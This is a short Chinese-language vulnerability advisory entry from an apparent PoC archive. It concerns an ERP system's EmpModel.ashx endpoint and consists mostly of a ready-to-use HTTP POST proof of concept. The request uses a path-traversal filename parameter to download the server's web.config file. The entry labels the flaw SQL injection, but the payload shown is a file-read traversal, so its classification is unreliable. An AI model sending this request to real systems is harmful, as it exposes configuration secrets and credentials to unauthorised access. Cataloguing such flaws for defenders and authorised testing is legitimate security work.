---
title: 天健智能ERP系统EmpModel.ashx存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: ''
published: '2026-10-08'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2026-11808.html
biupoc_url: https://poc.biu.life/ti/Ttts8E8W_8MNvlaDOhC5whwpNbi2iU7cTWnUs1TibTc1Ks-e6jyrtUcOG6NKjicnE93M9PfQLJn8I6fJAOGXAXJT-RZ0ky-jgW7IfUv80jIPkg
references:
- https://www.ddpoc.com/DVB-2026-11808.html
---

# 天健智能ERP系统EmpModel.ashx存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ttts8E8W_8MNvlaDOhC5whwpNbi2iU7cTWnUs1TibTc1Ks-e6jyrtUcOG6NKjicnE93M9PfQLJn8I6fJAOGXAXJT-RZ0ky-jgW7IfUv80jIPkg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **收录日期**：2026-10-08
- **PoC 状态**：Public

## 描述

天健智能ERP系统EmpModel.ashx存在SQL注入漏洞，攻击者可以利用此漏洞获取数据库敏感数据。

## PoC

```http
POST /ashx/EmpModel.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

downloadfile=1&filename=../web.config
```

独立文件：[`pocs/2026/2026_天健智能erp系统empmodel-ashx存在sql注入漏洞.http`](../../pocs/2026/2026_天健智能erp系统empmodel-ashx存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2026-11808.html
